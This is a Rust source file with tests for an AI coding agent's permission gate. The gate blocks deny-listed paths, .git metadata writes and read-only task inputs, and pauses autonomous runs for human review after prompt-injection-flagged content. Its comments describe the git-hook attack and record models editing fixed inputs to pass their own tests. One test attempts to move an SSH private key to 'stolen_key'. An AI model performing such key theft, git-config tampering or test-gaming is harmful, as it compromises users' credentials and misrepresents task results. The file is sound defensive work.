use std::collections::HashSet;
use std::path::{Path, PathBuf};
use std::sync::{Arc, Mutex};

use async_trait::async_trait;

use crate::{
    ActionKind, AutonomousMode, InjectionTaint, PermissionDecision, PermissionGate,
    PermissionPrompter, PermissionRequest, PermissionTarget, PlanMode, UserResponse,
    editor_approval, path_is_denied,
};

/// The one `Internal` tool the autonomous injection pause also stops.
const FIELD_NOTES_PROPOSE: &str = "field_notes_propose";

/// Told to the model on a plan-mode denial. This is a backstop message: in
/// plan mode the agent doesn't offer mutating tools at all, so reaching it
/// means the model invented a call to a tool it wasn't offered.
const PLAN_MODE_DENIAL: &str = "plan mode is active — no file modifications or command execution \
until the user approves the plan and switches to Act mode. Explore with the read/search \
tools and record your plan with set_tasks instead.";

/// Told to the model when an autonomous-mode edit/write target resolves
/// outside the worktree it was launched in. Unlike every other denial
/// reason in this gate, this one has no interactive-mode equivalent to
/// point back to (autonomous mode has no confirmation modal for a human to
/// reject it from) — see the "gap found during design" note in the Phase
/// 11c design doc for why this check exists at all.
const AUTONOMOUS_OUTSIDE_CWD_DENIAL: &str =
    "target is outside the autonomous session's worktree boundary — file edits in \
     autonomous mode are confined to the working directory the session was launched in.";

/// Told to the model when an MCP tool call reaches autonomous mode. There is
/// no way to pre-approve an MCP tool the way `[[permissions.allowed_commands]]`
/// pre-approves a shell command, and autonomous mode has no human to prompt —
/// so denial is the only safe behavior, consistent with `ActionKind::McpTool`
/// being "always confirm-gated, uniformly" (see its doc comment in `lib.rs`).
const AUTONOMOUS_MCP_TOOL_DENIAL: &str =
    "MCP tools require interactive confirmation and cannot run in autonomous mode";

/// Told to the model when a `remember_preference` call reaches autonomous
/// mode. Same reasoning as `AUTONOMOUS_MCP_TOOL_DENIAL`: there is no human
/// to review the proposed change, and this file's effect isn't scoped to
/// the current worktree the way `is_outside_autonomous_worktree` already
/// bounds ordinary Write/Delete actions.
const AUTONOMOUS_MEMORY_DENIAL: &str =
    "remembering preferences requires interactive confirmation and cannot happen in autonomous mode";

/// Told to the model when a `memory_write`/`memory_forget` call reaches
/// autonomous mode. Same reasoning as `AUTONOMOUS_MEMORY_DENIAL`: the
/// change persists outside the project working tree, with no
/// checkpoint/rollback safety net, and there is no human present to
/// review it.
const AUTONOMOUS_PERSISTENT_MEMORY_DENIAL: &str =
    "remembering or forgetting persistent memory requires interactive confirmation and cannot \
     happen in autonomous mode";

/// Told to the model when a `repl_send`/`repl_stop` call reaches
/// autonomous mode. `repl_start` (the `Execute`-tier action that would
/// actually spawn the process) is already hidden from the model in
/// autonomous mode (`AUTONOMOUS_HIDDEN_TOOLS` in `aivyx-core`), so this is
/// defense in depth — the same reasoning already applied to
/// `git_commit`'s target being permanently non-cacheable as a backstop
/// even though it's also hidden.
const AUTONOMOUS_INTERACT_DENIAL: &str =
    "interacting with a REPL/process session cannot happen in autonomous mode";

/// Told to the model when a Write/Delete/Move target touches `.git`
/// metadata (audit finding A1, 2026-10-02). Hard-denied at the same tier
/// as `deny_paths` — before any prompt, in every mode — because a write
/// here (a hooks script, `core.fsmonitor`/`filter.<x>.clean` in `.git/config`
/// or a tracked `.gitattributes`) makes a *later*, unconfined git
/// invocation (the pre-write checkpoint's `git add -A`, `git_read`,
/// `git_commit`) run an attacker-chosen program, turning "may edit files"
/// into "may run any program."
const GIT_METADATA_WRITE_DENIAL: &str = "Writing inside .git (or the global git config) is \
    blocked: git runs programs named there (hooks, filters, fsmonitor). Ask the user to change \
    git settings themselves.";

/// Why a write to a `read_only_paths` entry is refused, worded for the
/// model: in the build tests a model edited a brief's data, and another a
/// test's expected value taken from the brief, to make its own wrong tests
/// pass.
const READ_ONLY_DENIAL: &str = "This file is a fixed input of the task (read_only_paths): it \
    can be read but not changed. If a test disagrees with it, the test or the code is wrong; \
    fix that instead.";

/// Identifies a "class" of requests for the Always-Allow cache. Scoped to
/// the exact target (and action), not the whole tool — approving one write
/// must not silently bless every future write anywhere.
#[derive(Debug, Clone, PartialEq, Eq, Hash)]
enum PermissionKey {
    Path {
        action: ActionKind,
        path: PathBuf,
    },
    Command {
        program: String,
        args: Vec<String>,
    },
    Other {
        action: ActionKind,
        description: String,
    },
    /// No `action` field, same reasoning as `Command`'s own key: a `Move`
    /// target only ever pairs with `ActionKind::Move`, so the shape is
    /// already 1:1 without it.
    Move {
        from: PathBuf,
        to: PathBuf,
    },
}

impl PermissionKey {
    fn from_request(request: &PermissionRequest) -> Self {
        match &request.target {
            PermissionTarget::Path(path) => PermissionKey::Path {
                action: request.action,
                path: path.clone(),
            },
            PermissionTarget::Command { program, args } => PermissionKey::Command {
                program: program.clone(),
                args: args.clone(),
            },
            PermissionTarget::Other(description) => PermissionKey::Other {
                action: request.action,
                description: description.clone(),
            },
            PermissionTarget::Move { from, to } => PermissionKey::Move {
                from: from.clone(),
                to: to.clone(),
            },
        }
    }
}

/// The real `PermissionGate`: hard-blocks `deny_paths`, auto-allows reads
/// and `Internal` (session-state-only) actions, denies everything else
/// outright while plan mode is active, otherwise prompts (with an
/// in-memory, per-exact-target Always-Allow cache for the rest of the
/// session).
/// What the model is told when the user says no: with their note, when
/// they gave one, so it needn't guess why.
fn denial_reason(note: Option<&str>) -> String {
    match note.map(str::trim).filter(|note| !note.is_empty()) {
        Some(note) => format!("the user denied this action and said: {note}"),
        None => "the user denied this action".to_string(),
    }
}

pub struct ConfirmationGate {
    prompter: Arc<dyn PermissionPrompter>,
    deny_paths: Vec<PathBuf>,
    /// Readable, never written, deleted or moved: the task's fixed inputs.
    /// Same matching as `deny_paths` (a prefix, or a bare file-name glob).
    read_only_paths: Vec<PathBuf>,
    plan_mode: PlanMode,
    autonomous_mode: AutonomousMode,
    cwd: PathBuf,
    always_allow: Mutex<HashSet<PermissionKey>>,
    /// The subset of keys in `always_allow` seeded from
    /// `[[permissions.allowed_commands]]` at construction, rather than
    /// earned via an interactive Always Allow during this session. Tracked
    /// separately so `forget_always_allow` can tell the two apart: a
    /// conversation-history record disappearing (compaction, `/clear`)
    /// invalidates only the session-earned kind — a standing config-file
    /// declaration was never justified by that history record in the first
    /// place, and has no reason to stop applying just because it did (Task 8
    /// review Finding 2, security audit, 2026-09-16). Immutable after
    /// construction — nothing in this codebase adds to `always_allow` from
    /// config after `new`.
    pre_approved: HashSet<PermissionKey>,
    editor_approval_enabled: bool,
    injection_taint: InjectionTaint,
}

/// Tells Aivyx Wardcorn, if it runs, that the model asked for this path.
fn report_refusal(request: &PermissionRequest, path: &Path) {
    let kind = if request.action == ActionKind::Read {
        aivyx_report::Kind::RefusedRead
    } else {
        aivyx_report::Kind::RefusedWrite
    };
    aivyx_report::refused(kind, path, &request.tool_name);
}

impl ConfirmationGate {
    /// `pre_approved_commands` seeds the Always-Allow cache directly (as
    /// `(program, args)` pairs) rather than requiring an interactive
    /// confirmation the first time — these represent commands the user
    /// already trusted by writing them into config, so an additional
    /// "are you sure" click adds friction without a security benefit. This
    /// is the "command-level allowlisting" trust tier: `run_command` only
    /// ever runs entries from this same list, and `run_shell` treats an
    /// exact match against it as pre-approved before falling back to the
    /// normal confirm-then-cache flow for anything else.
    ///
    /// `editor_approval_enabled` gates the editor-side answer race in
    /// `check` below (`docs/superpowers/specs/
    /// 2026-07-19-editor-approval-integration-design.md`) — when `false`,
    /// `check` behaves exactly as it did before this feature existed.
    pub fn new(
        prompter: Arc<dyn PermissionPrompter>,
        deny_paths: Vec<PathBuf>,
        pre_approved_commands: Vec<(String, Vec<String>)>,
        plan_mode: PlanMode,
        autonomous_mode: AutonomousMode,
        cwd: PathBuf,
        editor_approval_enabled: bool,
    ) -> Self {
        let pre_approved: HashSet<PermissionKey> = pre_approved_commands
            .into_iter()
            .map(|(program, args)| PermissionKey::Command { program, args })
            .collect();
        Self {
            prompter,
            deny_paths,
            read_only_paths: Vec::new(),
            plan_mode,
            autonomous_mode,
            cwd,
            always_allow: Mutex::new(pre_approved.clone()),
            pre_approved,
            editor_approval_enabled,
            injection_taint: InjectionTaint::new(),
        }
    }

    /// Attaches the shared `InjectionTaint` handle the agent (which
    /// writes to it) and the TUI's autonomous driver (which reads it to
    /// decide when to stop) also hold — must be the *same* instance for
    /// the pause behavior below to fire. Without a call to this, the gate
    /// keeps its own private, never-flagged instance and behaves exactly
    /// as it did before this feature existed. See docs/superpowers/specs/
    /// 2026-07-22-autonomous-mode-injection-guard-design.md.
    pub fn with_injection_taint(mut self, injection_taint: InjectionTaint) -> Self {
        self.injection_taint = injection_taint;
        self
    }

    /// Sets the task's fixed inputs: paths the model may read but not
    /// change (`[permissions] read_only_paths`, already resolved). Without
    /// a call to this, nothing is read-only.
    pub fn with_read_only_paths(mut self, read_only_paths: Vec<PathBuf>) -> Self {
        self.read_only_paths = read_only_paths;
        self
    }

    /// True if this request would write, delete or move a read-only path
    /// (either end, for a `Move`).
    fn changes_read_only(&self, request: &PermissionRequest) -> bool {
        if !matches!(
            request.action,
            ActionKind::Write | ActionKind::Delete | ActionKind::Move
        ) {
            return false;
        }
        let hit = |path: &Path| path_is_denied(path, &self.read_only_paths);
        match &request.target {
            PermissionTarget::Path(path) => hit(path),
            // Moving a directory that contains a read-only path relocates it
            // too: `from` is also checked as an ancestor of each entry.
            // (Single-component pattern entries are matched against the
            // directory's contents by `move_file` itself.)
            PermissionTarget::Move { from, to } => {
                hit(from)
                    || hit(to)
                    || self
                        .read_only_paths
                        .iter()
                        .any(|entry| !aivyx_confine::is_bare_pattern(entry) && entry.starts_with(from))
            }
            PermissionTarget::Command { .. } | PermissionTarget::Other(_) => false,
        }
    }

    /// The path of this request that `deny_paths` covers, if one does.
    fn denied_path<'a>(&self, request: &'a PermissionRequest) -> Option<&'a Path> {
        let denied = |path: &&'a PathBuf| path_is_denied(path, &self.deny_paths);
        match &request.target {
            PermissionTarget::Path(path) => Some(path).filter(denied),
            PermissionTarget::Move { from, to } => [from, to].into_iter().find(denied),
            PermissionTarget::Command { .. } | PermissionTarget::Other(_) => None,
        }
        .map(PathBuf::as_path)
    }

    /// The path with which this request would write/delete/move something at or under a
    /// `.git` directory (either endpoint, for a `Move`). Checked at the same
    /// tier as `denied_path` — see `GIT_METADATA_WRITE_DENIAL`'s doc comment
    /// for why this must be a hard, unconditional block rather than an
    /// ordinary prompt.
    fn git_metadata_path<'a>(&self, request: &'a PermissionRequest) -> Option<&'a Path> {
        if !matches!(
            request.action,
            ActionKind::Write | ActionKind::Delete | ActionKind::Move
        ) {
            return None;
        }
        let touches = |path: &&PathBuf| {
            crate::touches_git_metadata(path) || crate::touches_global_git_config(path)
        };
        match &request.target {
            PermissionTarget::Path(path) => Some(path).filter(touches),
            PermissionTarget::Move { from, to } => [from, to].into_iter().find(touches),
            // Deliberately out of scope: a `Command`/`Other` target (e.g.
            // `run_shell`, `git_commit`'s own `Command` target) is never a
            // path this check could inspect, and — unlike a path-based
            // Write/Delete/Move, which can slip through on the strength of
            // a single prior approval — it already can't reach `.git` this
            // way without an explicit, per-exact-argv approval of its own
            // (a shell command string isn't resolved/compared as a path at
            // all here), and is hidden from the model entirely in
            // autonomous mode (`AUTONOMOUS_HIDDEN_TOOLS`).
            PermissionTarget::Command { .. } | PermissionTarget::Other(_) => None,
        }
        .map(PathBuf::as_path)
    }

    /// The autonomous-mode edit boundary: a `Write`/`Delete`/`Move` action
    /// is only in-scope if every path it touches is at-or-under `cwd` — for
    /// `Move` that means both `from` and `to`. Only meaningful for
    /// autonomous mode — interactive mode relies on a human seeing the
    /// target in the confirmation modal instead (see the Phase 11c design
    /// doc's "gap found during design" section).
    fn is_outside_autonomous_worktree(&self, request: &PermissionRequest, cwd: &Path) -> bool {
        if !matches!(
            request.action,
            ActionKind::Write | ActionKind::Delete | ActionKind::Move
        ) {
            return false;
        }
        match &request.target {
            PermissionTarget::Path(path) => !path.starts_with(cwd),
            PermissionTarget::Move { from, to } => !from.starts_with(cwd) || !to.starts_with(cwd),
            PermissionTarget::Command { .. } | PermissionTarget::Other(_) => false,
        }
    }

    /// Races the terminal's own prompt against a possible editor-side
    /// answer to the same pending request. When editor-approval is
    /// disabled, or there's no structured content to offer the editor for
    /// this particular request (e.g. a binary-file diff gap), falls back
    /// to the terminal path unchanged — exactly as `check` behaved before
    /// this feature existed.
    async fn resolve_via_prompter_or_editor(&self, request: &PermissionRequest) -> UserResponse {
        if !self.editor_approval_enabled {
            return self.prompter.prompt(request).await;
        }

        let request_id = uuid::Uuid::new_v4().to_string();
        let Some(pending) = editor_approval::build_pending_request(request, request_id.clone(), &self.cwd)
        else {
            return self.prompter.prompt(request).await;
        };
        let (Some(req_path), Some(resp_path)) = (
            editor_approval::request_path(&self.cwd),
            editor_approval::response_path(&self.cwd),
        ) else {
            return self.prompter.prompt(request).await;
        };

        if editor_approval::write_pending_request(&req_path, &pending)
            .await
            .is_err()
        {
            return self.prompter.prompt(request).await;
        }

        // Taken away however this ends: a cancelled turn drops this future,
        // and the editor must not go on offering what nobody waits for.
        let _offer = editor_approval::Offer { request: req_path, response: resp_path.clone(), request_id: request_id.clone() };
        tokio::select! {
            response = self.prompter.prompt(request) => response,
            response = editor_approval::poll_for_response(&resp_path, &request_id) => response,
        }
    }
}

/// Why an autonomous run refuses something once flagged content was
/// ingested this session (`source` names where it came from). Shared with
/// the tool executor, which refuses to start a playbook run on it.
pub fn injection_pause_denial(source: &str) -> String {
    format!(
        "permission denied: flagged content was ingested this session \
         (possible prompt injection from {source}) — autonomous mode is \
         pausing for human review"
    )
}

/// What the tier walk does with a request that passes every deny tier and
/// would be put to the user.
#[derive(Debug, Clone, Copy, PartialEq, Eq)]
enum OnAsk {
    /// `check`: ask the user (terminal or editor).
    Prompt,
    /// `check_preapproved`: the user already approved the whole run (a
    /// playbook's plan text), so allow it without asking and without
    /// touching the Always-Allow cache — except a network request once
    /// the session is injection-flagged, which still asks.
    Allow,
}

impl ConfirmationGate {
    /// The one tier walk behind both `check` and `check_preapproved`:
    /// deny_paths, the `.git`/global-git-config block, read-only paths, the
    /// tainted field-note proposal, the Read/Internal fast path, plan mode,
    /// every autonomous-mode denial (MCP, memory, interact, injection
    /// taint, the worktree boundary, commands not in `allowed_commands`),
    /// then the Always-Allow cache. Only the very last step, where `check`
    /// would prompt, depends on `on_ask`, so a pre-approved call can never
    /// skip a deny tier.
    async fn decide(&self, request: &PermissionRequest, on_ask: OnAsk) -> PermissionDecision {
        if let Some(path) = self.denied_path(request) {
            report_refusal(request, path);
            tracing::warn!(
                tool = %request.tool_name,
                action = ?request.action,
                target = ?request.target,
                "permission denied: target is under a deny_paths entry"
            );
            return PermissionDecision::Deny(Some(
                "target is under a configured deny_paths entry (hard-blocked)".to_string(),
            ));
        }

        if let Some(path) = self.git_metadata_path(request) {
            report_refusal(request, path);
            tracing::warn!(
                tool = %request.tool_name,
                action = ?request.action,
                target = ?request.target,
                "permission denied: target touches .git metadata"
            );
            return PermissionDecision::Deny(Some(GIT_METADATA_WRITE_DENIAL.to_string()));
        }

        if self.changes_read_only(request) {
            tracing::warn!(
                tool = %request.tool_name,
                action = ?request.action,
                target = ?request.target,
                "permission denied: target is a read-only fixed input"
            );
            return PermissionDecision::Deny(Some(READ_ONLY_DENIAL.to_string()));
        }

        // A field-notes proposal is `Internal` (the operator's review of the
        // queue is its gate), but once an unattended run has ingested
        // injection-flagged content it is refused like a write: the run is
        // paused for human review, and what it read since should not reach
        // the queue either.
        if request.tool_name == FIELD_NOTES_PROPOSE
            && self.autonomous_mode.active()
            && let Some(finding) = self.injection_taint.current()
        {
            tracing::warn!(
                tool = %request.tool_name,
                source = %finding.source,
                "permission denied: field-note proposal after injection-flagged content"
            );
            return PermissionDecision::Deny(Some(injection_pause_denial(&finding.source)));
        }

        if matches!(request.action, ActionKind::Read | ActionKind::Internal) {
            return PermissionDecision::Allow;
        }

        // Everything past this point mutates or executes. The plan-mode
        // check MUST sit before the Always-Allow cache and the pre-approved
        // `allowed_commands` lookup below — an approval granted before plan
        // mode was entered must not leak through it.
        if self.plan_mode.active() {
            tracing::warn!(
                tool = %request.tool_name,
                action = ?request.action,
                target = ?request.target,
                "permission denied: plan mode is active"
            );
            return PermissionDecision::Deny(Some(PLAN_MODE_DENIAL.to_string()));
        }

        // Autonomous mode: resolve deterministically, never prompt (there is
        // no human to prompt). Checked before the Always-Allow cache lookup
        // below because the cwd-boundary check applies to Write/Delete
        // targets that the cache path doesn't otherwise examine.
        if self.autonomous_mode.active() {
            // Gate on the action, not the target: every MCP tool call
            // currently uses `PermissionTarget::Other`, but this check must
            // not depend on that implementation detail staying true. There
            // is no pre-approval tier for MCP tools, so denial is
            // unconditional here, unlike the Command branch below.
            if request.action == ActionKind::McpTool {
                tracing::warn!(
                    tool = %request.tool_name,
                    action = ?request.action,
                    target = ?request.target,
                    "permission denied: MCP tool call in autonomous mode"
                );
                return PermissionDecision::Deny(Some(AUTONOMOUS_MCP_TOOL_DENIAL.to_string()));
            }
            if request.action == ActionKind::Memory {
                tracing::warn!(
                    tool = %request.tool_name,
                    action = ?request.action,
                    target = ?request.target,
                    "permission denied: remember_preference call in autonomous mode"
                );
                return PermissionDecision::Deny(Some(AUTONOMOUS_MEMORY_DENIAL.to_string()));
            }
            if request.action == ActionKind::PersistentMemory {
                tracing::warn!(
                    tool = %request.tool_name,
                    action = ?request.action,
                    target = ?request.target,
                    "permission denied: memory_write/memory_forget call in autonomous mode"
                );
                return PermissionDecision::Deny(Some(
                    AUTONOMOUS_PERSISTENT_MEMORY_DENIAL.to_string(),
                ));
            }
            if request.action == ActionKind::Interact {
                tracing::warn!(
                    tool = %request.tool_name,
                    action = ?request.action,
                    target = ?request.target,
                    "permission denied: Interact call in autonomous mode"
                );
                return PermissionDecision::Deny(Some(AUTONOMOUS_INTERACT_DENIAL.to_string()));
            }
            if (matches!(
                request.action,
                ActionKind::Write | ActionKind::Delete | ActionKind::Move | ActionKind::Network
            ) || matches!(request.target, PermissionTarget::Command { .. }))
                && let Some(finding) = self.injection_taint.current()
            {
                tracing::warn!(
                    tool = %request.tool_name,
                    action = ?request.action,
                    target = ?request.target,
                    source = %finding.source,
                    "permission denied: injection-flagged content ingested this session"
                );
                return PermissionDecision::Deny(Some(injection_pause_denial(&finding.source)));
            }
            if self.is_outside_autonomous_worktree(request, &self.cwd) {
                tracing::warn!(
                    tool = %request.tool_name,
                    action = ?request.action,
                    target = ?request.target,
                    "permission denied: outside the autonomous worktree boundary"
                );
                return PermissionDecision::Deny(Some(AUTONOMOUS_OUTSIDE_CWD_DENIAL.to_string()));
            }
            return match &request.target {
                // Already passed the cwd-boundary check above (or wasn't a
                // Write/Delete/Move-on-Path(-like) target at all, e.g. a
                // Read/Internal target reaching here would be unusual since
                // tier 2 already caught those — but Other targets like
                // set_tasks's aren't Path/Command, so they fall here too
                // and must be allowed).
                PermissionTarget::Path(_) | PermissionTarget::Other(_) | PermissionTarget::Move { .. } => {
                    tracing::info!(
                        tool = %request.tool_name,
                        action = ?request.action,
                        target = ?request.target,
                        "permission allowed (autonomous mode, within worktree)"
                    );
                    PermissionDecision::Allow
                }
                PermissionTarget::Command { .. } => {
                    let key = PermissionKey::from_request(request);
                    if self.always_allow.lock().unwrap().contains(&key) {
                        tracing::info!(
                            tool = %request.tool_name,
                            action = ?request.action,
                            target = ?request.target,
                            "permission allowed (autonomous mode, pre-approved)"
                        );
                        PermissionDecision::AllowAlways
                    } else {
                        tracing::warn!(
                            tool = %request.tool_name,
                            action = ?request.action,
                            target = ?request.target,
                            "permission denied: not pre-approved and autonomous mode never prompts"
                        );
                        PermissionDecision::Deny(Some(
                            "not pre-approved, and autonomous mode has no one to prompt — add \
                             this to [[permissions.allowed_commands]] if it should be allowed"
                                .to_string(),
                        ))
                    }
                }
            };
        }

        // Network survived plan-mode's unconditional deny (checked above,
        // since Network is deliberately excluded from the Read|Internal
        // fast path) and, if autonomous mode is active, the taint/cwd
        // checks in the block above. Auto-allow with no prompt from here —
        // same UX as before this ActionKind existed, for the case that
        // actually matters (untainted, non-plan-mode use). Once the session
        // is flagged for prompt injection the same reasoning as autonomous
        // mode applies: a fetch URL can carry anything the session has read
        // out of the machine, so a flagged interactive session asks first
        // (falls through to the prompt below, like a write or a command).
        if request.action == ActionKind::Network && self.injection_taint.current().is_none() {
            return PermissionDecision::Allow;
        }

        // An already-approved REPL/process session (repl_send/repl_stop)
        // continuing to interact with a process repl_start already put
        // through the Execute tier above. Checked here — after plan-mode
        // and autonomous-mode denial, both of which already returned
        // above if active — not alongside the Read/Internal auto-allow
        // near the top of this function, which sits BEFORE plan-mode
        // specifically so a pre-plan-mode approval can't leak through it
        // (see that check's own comment). If Interact auto-allowed in
        // that same early tier, a session still running when the user
        // enters plan mode would keep silently accepting input during
        // it — exactly the leak-through failure mode that comment guards
        // against, just via a live process instead of a cached decision.
        //
        // In a flagged session, input to it asks first, like a command or a
        // fetch: a live shell can do anything either can. A poll or a stop
        // carries no input (`preview`) and stays allowed.
        let flagged = self.injection_taint.current().is_some();
        let flagged_input =
            request.action == ActionKind::Interact && flagged && request.preview.is_some();
        if request.action == ActionKind::Interact && !flagged_input {
            return PermissionDecision::Allow;
        }

        // `Memory` actions never participate in the Always-Allow cache,
        // in either direction — see ActionKind::Memory's doc comment for
        // why (the target description is fixed regardless of proposed
        // content, so caching would silently bless every future rewrite).
        //
        // A target `runs_code_later_for_request` flags (a shell startup
        // file, an XDG autostart entry, a systemd user unit) never
        // participates either, same direction: one approval must not
        // silently bless every future edit to a file that runs code
        // outside Landlock's confinement scope. Enforced *here*, in the
        // gate, rather than only in each frontend's option list — a
        // frontend omitting "Always Allow" from what it offers doesn't
        // stop it from mapping some other answer (or a stale/buggy
        // client) to `UserResponse::AllowAlways` anyway; the gate is the
        // one place every frontend's answer actually passes through, so
        // it's the only place this can be enforced uniformly (fix round 1,
        // audit finding M1, 2026-10-02).
        let runs_code_later = crate::runs_code_later_for_request(request).is_some();
        let never_cached = request.action == ActionKind::Memory || flagged_input || runs_code_later;
        let key = PermissionKey::from_request(request);
        if !never_cached && self.always_allow.lock().unwrap().contains(&key) {
            tracing::info!(
                tool = %request.tool_name,
                action = ?request.action,
                target = ?request.target,
                "permission allowed (cached Always-Allow)"
            );
            return PermissionDecision::AllowAlways;
        }

        // The prompt step. A pre-approved request (a playbook step the user
        // approved as part of the run's plan text) is allowed here instead,
        // once: nothing is cached, so a later ordinary call still asks.
        // Except a network request in an injection-flagged session: the
        // run's approval doesn't cover a fetch once the session is flagged
        // (a URL can carry anything it has read), so it asks as `check`
        // does. (Untainted network was allowed above; under --auto a
        // tainted one was denied above.)
        // Input to a live session is the same.
        let tainted_network = request.action == ActionKind::Network && flagged;
        if on_ask == OnAsk::Allow && !tainted_network && !flagged_input {
            tracing::info!(
                tool = %request.tool_name,
                action = ?request.action,
                target = ?request.target,
                "permission allowed (pre-approved run)"
            );
            return PermissionDecision::Allow;
        }

        let decision = match self.resolve_via_prompter_or_editor(request).await {
            UserResponse::Allow => PermissionDecision::Allow,
            UserResponse::AllowAlways if runs_code_later => {
                // Downgraded to a one-time Allow, never cached, regardless
                // of what the frontend's prompter actually answered — see
                // the comment above.
                tracing::info!(
                    tool = %request.tool_name,
                    action = ?request.action,
                    target = ?request.target,
                    "an AllowAlways answer was downgraded to a one-time Allow \
                     (target runs code outside the sandbox later)"
                );
                PermissionDecision::Allow
            }
            UserResponse::AllowAlways => {
                if !never_cached {
                    self.always_allow.lock().unwrap().insert(key);
                }
                PermissionDecision::AllowAlways
            }
            UserResponse::Deny(note) => PermissionDecision::Deny(Some(denial_reason(note.as_deref()))),
        };
        match &decision {
            PermissionDecision::Deny(_) => tracing::warn!(
                tool = %request.tool_name,
                action = ?request.action,
                target = ?request.target,
                "permission denied by user"
            ),
            _ => tracing::info!(
                tool = %request.tool_name,
                action = ?request.action,
                target = ?request.target,
                always = %matches!(decision, PermissionDecision::AllowAlways),
                "permission allowed by user"
            ),
        }
        decision
    }
}

#[async_trait]
impl PermissionGate for ConfirmationGate {
    async fn check(&self, request: &PermissionRequest) -> PermissionDecision {
        self.decide(request, OnAsk::Prompt).await
    }

    /// Every tier `check` applies, unchanged; only where `check` would
    /// prompt, this allows instead (see `decide`).
    async fn check_preapproved(&self, request: &PermissionRequest) -> PermissionDecision {
        self.decide(request, OnAsk::Allow).await
    }

    /// See the trait doc comment. Computes the key exactly the way `check`
    /// itself does (`PermissionKey::from_request`), so a request rebuilt
    /// from a historical `ToolCall` via the same `Tool::permission_request`
    /// call `check` originally used is guaranteed to hash and compare equal
    /// to whatever was inserted when that call was first approved.
    ///
    /// Deliberately never removes a key in `pre_approved`: that tier was
    /// seeded from `[[permissions.allowed_commands]]` at construction, not
    /// earned by an interactive approval this session recorded in history —
    /// a conversation-history record disappearing (compaction, `/clear`)
    /// has no bearing on whether the operator's config still trusts the
    /// command, and evicting it would strand `--auto` mode (which never
    /// prompts) with a command it can now only ever deny (Task 8 review
    /// Finding 2, security audit, 2026-09-16).
    fn forget_always_allow(&self, request: &PermissionRequest) {
        let key = PermissionKey::from_request(request);
        if self.pre_approved.contains(&key) {
            return;
        }
        let removed = self.always_allow.lock().unwrap().remove(&key);
        if removed {
            tracing::info!(
                tool = %request.tool_name,
                action = ?request.action,
                target = ?request.target,
                "evicted a stale Always-Allow cache entry (its recording turn-group was dropped by compaction)"
            );
        }
    }
}

#[cfg(test)]
mod tests {
    use super::*;
    use crate::InjectionFinding;
    use std::sync::atomic::{AtomicUsize, Ordering};

    struct FakePrompter {
        response: UserResponse,
        calls: AtomicUsize,
    }

    #[async_trait]
    impl PermissionPrompter for FakePrompter {
        async fn prompt(&self, _request: &PermissionRequest) -> UserResponse {
            self.calls.fetch_add(1, Ordering::SeqCst);
            self.response.clone()
        }
    }

    fn write_request(path: &str) -> PermissionRequest {
        PermissionRequest {
            tool_name: "write_file".to_string(),
            action: ActionKind::Write,
            target: PermissionTarget::Path(PathBuf::from(path)),
            arguments_preview: serde_json::json!({}),
            preview: None,
            diff: None,
        }
    }

    fn read_request(path: &str) -> PermissionRequest {
        PermissionRequest {
            action: ActionKind::Read,
            ..write_request(path)
        }
    }

    fn move_request(from: &str, to: &str) -> PermissionRequest {
        PermissionRequest {
            tool_name: "move_file".to_string(),
            action: ActionKind::Move,
            target: PermissionTarget::Move {
                from: PathBuf::from(from),
                to: PathBuf::from(to),
            },
            arguments_preview: serde_json::json!({}),
            preview: None,
            diff: None,
        }
    }

    fn read_only_gate(prompter: Arc<FakePrompter>) -> (ConfirmationGate, PlanMode, AutonomousMode) {
        let (plan, auto) = (PlanMode::new(), AutonomousMode::new());
        let gate = ConfirmationGate::new(
            prompter,
            vec![],
            vec![],
            plan.clone(),
            auto.clone(),
            PathBuf::from("/work/app"),
            false,
        )
        .with_read_only_paths(vec![
            PathBuf::from("/work/app/BRIEF.md"),
            PathBuf::from("/work/app/data"),
            PathBuf::from("*.lock"),
        ]);
        (gate, plan, auto)
    }

    #[tokio::test]
    async fn read_only_paths_refuse_every_change_in_every_mode_without_asking() {
        let prompter = Arc::new(FakePrompter {
            response: UserResponse::Allow,
            calls: AtomicUsize::new(0),
        });
        let (gate, plan, auto) = read_only_gate(prompter.clone());
        let delete = PermissionRequest {
            action: ActionKind::Delete,
            ..write_request("/work/app/BRIEF.md")
        };
        let requests = [
            write_request("/work/app/data/airports.csv"),
            write_request("/work/app/Cargo.lock"),
            delete,
            move_request("/work/app/data/a.csv", "/work/app/b.csv"),
            move_request("/work/app/notes.md", "/work/app/BRIEF.md"),
        ];
        for (planning, autonomous) in [(false, false), (false, true), (true, false)] {
            plan.set_active(planning);
            auto.set_active(autonomous);
            for request in &requests {
                let PermissionDecision::Deny(Some(reason)) = gate.check(request).await else {
                    panic!("{:?} was not denied", request.target);
                };
                assert!(reason.contains("fixed input"), "{reason}");
            }
        }
        assert_eq!(prompter.calls.load(Ordering::SeqCst), 0);
    }

    #[tokio::test]
    async fn read_only_paths_still_allow_reads_and_other_files() {
        let prompter = Arc::new(FakePrompter {
            response: UserResponse::Allow,
            calls: AtomicUsize::new(0),
        });
        let (gate, _, _) = read_only_gate(prompter.clone());
        let read = gate.check(&read_request("/work/app/data/airports.csv")).await;
        assert!(matches!(read, PermissionDecision::Allow));
        let other = gate.check(&write_request("/work/app/src/main.rs")).await;
        assert!(matches!(other, PermissionDecision::Allow));
        // `data` is a directory prefix, not a name prefix.
        let near = gate.check(&write_request("/work/app/database.rs")).await;
        assert!(matches!(near, PermissionDecision::Allow));
    }

    #[tokio::test]
    async fn deny_paths_blocks_a_move_whose_source_matches() {
        let prompter = Arc::new(FakePrompter {
            response: UserResponse::Allow,
            calls: AtomicUsize::new(0),
        });
        let gate = ConfirmationGate::new(
            prompter.clone(),
            vec![PathBuf::from("/home/user/.ssh")],
            vec![],
            PlanMode::new(),
            AutonomousMode::new(),
            PathBuf::from("/home/user/project"),
            false,
        );

        let decision = gate
            .check(&move_request(
                "/home/user/.ssh/id_ed25519",
                "/home/user/project/stolen_key",
            ))
            .await;

        assert!(matches!(decision, PermissionDecision::Deny(_)));
        assert_eq!(prompter.calls.load(Ordering::SeqCst), 0);
    }

    #[tokio::test]
    async fn deny_paths_blocks_a_move_whose_destination_matches() {
        let prompter = Arc::new(FakePrompter {
            response: UserResponse::Allow,
            calls: AtomicUsize::new(0),
        });
        let gate = ConfirmationGate::new(
            prompter.clone(),
            vec![PathBuf::from("/home/user/.config/aivyx-coder")],
            vec![],
            PlanMode::new(),
            AutonomousMode::new(),
            PathBuf::from("/home/user/project"),
            false,
        );

        let decision = gate
            .check(&move_request(
                "/home/user/project/notes.txt",
                "/home/user/.config/aivyx-coder/notes.txt",
            ))
            .await;

        assert!(matches!(decision, PermissionDecision::Deny(_)));
        assert_eq!(prompter.calls.load(Ordering::SeqCst), 0);
    }

